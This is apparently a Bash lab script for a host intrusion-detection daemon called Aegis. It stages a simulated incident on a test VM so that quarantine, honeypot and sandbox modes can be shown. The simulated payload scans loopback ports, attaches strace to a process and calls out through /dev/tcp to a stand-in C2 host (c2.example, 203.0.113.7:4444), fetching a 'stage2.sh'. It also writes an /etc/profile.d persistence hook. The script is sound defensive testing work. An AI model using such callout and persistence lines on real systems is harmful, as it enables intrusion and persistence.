#!/usr/bin/env bash
# SPDX-License-Identifier: MIT OR Apache-2.0
#
# Stage one incident on a test box and show how Aegis builds it.
#
#   sudo examples/lab/run.sh              (PACE=0 to skip the pauses)
#   sudo MODE=enforce examples/lab/run.sh (aegisd in enforce mode)
#   sudo MODE=enforce NETWORK=honeypot examples/lab/run.sh
#   sudo MODE=enforce FILESYSTEM=overlay examples/lab/run.sh
#
# Needs root on a Rocky Linux 10 VM you don't mind poking, with aegisd
# running in MODE (audit unless you say otherwise) and strace
# installed. Nothing here is malware.
# The "payload" is a copy of the host's own bash, run from a temp
# directory. It knocks on 30 closed loopback ports, then a copy of
# strace attaches to a sleep the script started as a throwaway service,
# and detaches two seconds later. Nothing leaves the host, and nothing
# outside the script's own temp directory and unit is touched. On exit,
# even on Ctrl-C, it stops the unit and removes the temp directory. The
# incident stays in /var/lib/aegis-v2/incidents.
#
# With MODE=enforce, aegisd quarantines the tree: the copies of bash
# and strace are held, moved into their own scope, frozen and cut off.
# The script shows that, then kills the incident on exit.
#
# With NETWORK=honeypot too (quarantine.network = "honeypot" and
# aegis-honeypot.socket running), the tree isn't frozen. Its network
# goes to the honeypot on loopback, and the bash copy calls home: it
# looks up c2.example, sends an HTTP request there, and sends a line to
# a raw port on 203.0.113.7, a documentation address. Every one of those
# lands in the honeypot, and the script shows what the incident filed.
# Those steps only run in honeypot mode.
#
# With FILESYSTEM=overlay instead (quarantine.filesystem = "overlay"
# and network = "drop"), aegisd copies the frozen tree into a box and
# the copy runs on there. Once boxed, the bash copy writes a second
# stage into the temp directory and a login hook into /etc/profile.d.
# Both land in the box's image, never on the host, and the script shows
# that, then the diff, the kill, a merge dry run and the discard.
set -euo pipefail

MODE=${MODE:-audit}
NETWORK=${NETWORK:-drop}
FILESYSTEM=${FILESYSTEM:-refuse}
case $MODE in
audit) WANT=would_quarantine ;;
enforce) WANT=quarantined ;;
*)
	echo "run.sh: MODE is audit or enforce, not $MODE" >&2
	exit 1
	;;
esac
case $NETWORK in
drop) ;;
honeypot) [ "$MODE" = enforce ] || {
	echo "run.sh: NETWORK=honeypot needs MODE=enforce" >&2
	exit 1
} ;;
*)
	echo "run.sh: NETWORK is drop or honeypot, not $NETWORK" >&2
	exit 1
	;;
esac
case $FILESYSTEM in
refuse) ;;
overlay) [ "$MODE" = enforce ] && [ "$NETWORK" = drop ] || {
	echo "run.sh: FILESYSTEM=overlay needs MODE=enforce and NETWORK=drop" >&2
	exit 1
} ;;
*)
	echo "run.sh: FILESYSTEM is refuse or overlay, not $FILESYSTEM" >&2
	exit 1
	;;
esac
SUFFIX=$(od -An -N4 -tx1 /dev/urandom | tr -d ' \n')
TARGET=aegis-lab-target-$SUFFIX.service

say() {
	printf '\n\033[1;36m# %s\033[0m\n' "$*"
	sleep "${PACE:-1.5}"
}
die() {
	echo "run.sh: $*" >&2
	exit 1
}

[ "$(id -u)" = 0 ] || die "run me as root"
command -v strace >/dev/null || die "needs strace (dnf install strace)"
read -r mode network filesystem < <(aegisctl --json status 2>/dev/null | python3 -c '
import json, sys
s = json.load(sys.stdin)
print(s["mode"], s.get("network", "drop"), s.get("filesystem", "refuse"))
') || die "aegisd isn't running (systemctl enable --now aegisd)"
[ "$mode" = "$MODE" ] || die "aegisd is in $mode mode; run with MODE=$mode, or set mode = \"$MODE\" and reload"
[ "$MODE" = audit ] || command -v nft >/dev/null || die "needs nft (dnf install nftables)"
if [ "$MODE" = enforce ] && [ "$network" != "$NETWORK" ]; then
	die "aegisd quarantines with network = \"$network\"; run with NETWORK=$network, or set it to \"$NETWORK\" and reload"
fi
if [ "$MODE" = enforce ] && [ "$filesystem" != "$FILESYSTEM" ]; then
	die "aegisd quarantines with filesystem = \"$filesystem\"; run with FILESYSTEM=$filesystem, or set it to \"$FILESYSTEM\" and reload"
fi
[ "$NETWORK" = drop ] || systemctl --no-pager is-active -q aegis-honeypot.socket ||
	die "aegis-honeypot.socket isn't running (systemctl enable --now aegis-honeypot.socket)"

WORK=$(mktemp -d /tmp/aegis-lab.XXXXXX)
ID=
KILLED=
cleanup() {
	set +e
	# A quarantined tree stays frozen, or observed, until someone ends it.
	[ "$MODE" = enforce ] && [ -n "$ID" ] && [ -z "$KILLED" ] && aegisctl incidents kill "$ID"
	# Whatever of the payload is still running, if the script stopped early.
	pkill -KILL -f "^$WORK/"
	systemctl --no-pager stop "$TARGET" 2>/dev/null
	systemctl --no-pager reset-failed "$TARGET" 2>/dev/null
	rm -rf "$WORK"
}
trap cleanup EXIT

# Incident ids, oldest first, so the new one is whatever wasn't there.
incident_ids() {
	aegisctl --json incidents list | python3 -c '
import json, sys
print("\n".join(sorted(i["id"] for i in json.load(sys.stdin))))
'
}
# Waits up to 20 s for an incident that wasn't there before to reach
# $WANT, and prints its id.
new_incident() {
	local id
	for _ in $(seq 40); do
		id=$(aegisctl --json incidents list | python3 -c '
import json, sys
before = set(sys.argv[1].split())
print(next((i["id"] for i in json.load(sys.stdin)
            if i["id"] not in before and i["verdict"] == sys.argv[2]), ""))
' "$before" "$WANT")
		[ -z "$id" ] || {
			echo "$id"
			return
		}
		sleep 0.5
	done
	return 1
}
before=$(incident_ids)

say "a stand-in for a system daemon: sleep, as $TARGET"
systemd-run --quiet --unit="$TARGET" sleep 300
PID=$(systemctl --no-pager show -p MainPID --value "$TARGET")
echo "pid $PID in system.slice/$TARGET"

say "the 'payload': copies of bash and strace in $WORK"
cp /usr/bin/bash /usr/bin/strace "$WORK/"
ls -l "$WORK"

say "run it: exec from /tmp, scan 30 closed loopback ports, then attach to pid $PID"
# The payload waits on this with bash's own read -t, which needs no
# fork: an unheld child of the tree would cost it the honeypot.
mkfifo "$WORK/wait"
# The scan runs in the copied bash itself: a redirection on a builtin
# connects without forking. The attach runs as its child, so both land
# in one process tree and one incident. It runs in the background: in
# enforce mode it's frozen part-way and never finishes on its own.
# Only the strace copy is ever forked, and it's a member of the
# incident, so aegisd holds it with the rest: honeypot mode observes
# only a tree it holds all of.
# In box mode it starts a session of its own, as a payload that
# daemonizes does: criu can't restore a tree whose terminal session is
# led by a process outside it, such as this script.
LAUNCH=()
[ "$FILESYSTEM" = refuse ] || LAUNCH=(setsid)
# shellcheck disable=SC2016 # expanded by the payload shell, not this one
"${LAUNCH[@]}" "$WORK/bash" -c '
for port in $(seq 47000 47029); do
	{ : <>"/dev/tcp/127.0.0.1/$port"; } 2>/dev/null || true
done
echo "scanned 30 ports"
"$1" -e trace=none -p "$2" 2>/dev/null &
read -rt 2 <>"$3/wait" || true
kill $! 2>/dev/null
wait
echo "attached to $2 for 2 s, then detached"
if [ "$5" = overlay ]; then
	# Box mode only. Wait to be the copy in the box, where the cgroup
	# namespace shows the box scope as /, then write two files: a second
	# stage, and a login hook that would run it. Outside a box, nothing
	# is written.
	# PID 1 not being systemd rules out a mere cgroup namespace.
	boxed() {
		local cg init
		read -r cg </proc/self/cgroup
		read -r init </proc/1/comm
		[ "$cg" = 0::/ ] && [ "$init" != systemd ]
	}
	for _ in $(seq 30); do
		boxed && break
		read -rt 1 <>"$3/wait" || true
	done
	boxed || exit 0
	printf "#!/bin/sh\necho stage two\n" >"$3/stage2.sh"
	printf "%s/stage2.sh\n" "$3" >/etc/profile.d/aegis-lab.sh
	# Still running, in the box, until the script kills it.
	read -rt 600 <>"$3/wait" || true
	exit 0
fi
[ "$4" = honeypot ] || exit 0
# Honeypot mode only. A name, an HTTP request and a raw port, all from
# this shell, and each only from inside an incident quarantine scope,
# where aegisd sends the traffic to the honeypot. Outside one, nothing
# is sent. read is a builtin: no fork.
quarantined() {
	local cg
	read -r cg </proc/self/cgroup
	[[ $cg == *-q.scope ]]
}
# The hold opens a moment after the move; until then a connect gets
# EPERM, so try for up to 10 s.
up=
for _ in 1 2 3 4 5 6 7 8 9 10; do
	quarantined && { exec 3<>/dev/tcp/c2.example/80; } 2>/dev/null && up=1 && break
	read -rt 1 <>"$3/wait" || true
done
[ -n "$up" ] || exit 0
printf "GET /stage2.sh HTTP/1.1\r\nHost: c2.example\r\nUser-Agent: lab\r\nConnection: close\r\n\r\n" >&3
read -rt 5 -u 3 || true
exec 3<&-
quarantined || exit 0
exec 4<>/dev/tcp/203.0.113.7/4444
printf "hello\n" >&4
exec 4<&-
# Still running, as an observed tree does, until the script kills it.
read -rt 600 <>"$3/wait" || true
' lab "$WORK/strace" "$PID" "$WORK" "$NETWORK" "$FILESYSTEM" &
PAYLOAD=$!
# Not a job of this shell any more: when the kill on exit takes it,
# bash would report it "Killed" with the whole payload quoted.
disown "$PAYLOAD"

ID=$(new_incident) || {
	# Whatever it reached, the newest new incident is ours: cleanup
	# kills it if it got as far as a quarantine scope.
	ID=$(comm -13 <(echo "$before") <(incident_ids) | tail -1)
	die "no new $WANT incident${ID:+ ($ID stopped short)}; check journalctl -u aegisd"
}
SCOPE=aegis-incident-$ID-q.scope
procs() {
	ps -o "${2:-pid,args}" -p "$(paste -sd, "/sys/fs/cgroup/aegis.slice/aegis-quarantine.slice/${1:-$SCOPE}/cgroup.procs")"
}
# The incident's STATE, from incidents list.
state() {
	aegisctl --json incidents list | python3 -c '
import json, sys
print(next(i.get("state") for i in json.load(sys.stdin) if i["id"] == sys.argv[1]))
' "$ID"
}
if [ "$MODE" = audit ]; then
	while kill -0 "$PAYLOAD" 2>/dev/null; do sleep 0.2; done
elif [ "$FILESYSTEM" = overlay ]; then
	BOX=aegis-incident-$ID-b.scope
	for _ in $(seq 60); do
		[ "$(state)" = boxed ] && break
		sleep 0.5
	done
	[ "$(state)" = boxed ] || die "$ID was quarantined but isn't boxed (state $(state)); see aegisctl incidents show $ID"
	say "quarantined, frozen, then copied into a box: the copy runs in $BOX"
	systemctl --no-pager show -p FreezerState "$BOX"
	procs "$BOX" pid,comm

	say "in the box it writes a second stage and a login hook; aegisctl incidents diff $ID"
	for _ in $(seq 40); do
		[ "$(aegisctl incidents diff "$ID" | grep -c '^added')" -ge 2 ] && break
		sleep 0.5
	done
	aegisctl incidents diff "$ID"

	say "neither reached the host"
	ls -l "$WORK/stage2.sh" /etc/profile.d/aegis-lab.sh 2>&1 || true
elif [ "$NETWORK" = drop ]; then
	say "quarantined: the tree is frozen in $SCOPE"
	systemctl --no-pager show -p FreezerState "$SCOPE"
	procs

	say "and cut off from the network"
	nft list table inet aegis
else
	state=$(state)
	[ "$state" = observing ] || die "$ID was quarantined but isn't observed (state $state); see aegisctl incidents show $ID"
	say "quarantined, and still running in $SCOPE"
	systemctl --no-pager show -p FreezerState "$SCOPE"
	procs

	say "its network goes to the honeypot; aegisd files what it caught every 10 s"
	# dns, http and raw: three sessions, the last filed up to 10 s after
	# its 5 s DNS grouping ends.
	for _ in $(seq 60); do
		n=$(aegisctl --json incidents show "$ID" | python3 -c '
import json, sys
print(sum(p["sessions"] for p in json.load(sys.stdin).get("honeypot", [])))
')
		[ "$n" -ge 3 ] && break
		sleep 0.5
	done
	echo "$n sessions filed"
fi

say "aegisctl incidents list"
aegisctl incidents list

say "aegisctl incidents timeline $ID"
aegisctl incidents timeline "$ID"

say "aegisctl incidents show $ID"
aegisctl incidents show "$ID"

say "the evidence on disk"
ls -l "/var/lib/aegis-v2/incidents/$ID"
if [ "$NETWORK" = honeypot ]; then
	say "every packet, as one pcap: aegisctl incidents pcap $ID"
	aegisctl incidents pcap "$ID" >"$WORK/incident.pcap"
	ls -l "$WORK/incident.pcap"
fi

if [ "$FILESYSTEM" = overlay ]; then
	say "done watching: aegisctl incidents kill $ID"
	aegisctl incidents kill "$ID"
	KILLED=1
	# The kill returns once the box is empty; the helper then unmounts
	# its image, and merge waits for that.
	for _ in $(seq 40); do
		mountpoint -q "/var/lib/aegis-v2/incidents/$ID/box/upper" || break
		sleep 0.5
	done

	say "what a merge would do, changing nothing: aegisctl incidents merge $ID --dry-run"
	aegisctl incidents merge "$ID" --dry-run

	say "nothing to keep: aegisctl incidents discard $ID --yes"
	aegisctl incidents discard "$ID" --yes
elif [ "$MODE" = enforce ]; then
	say "on exit: aegisctl incidents kill $ID"
fi
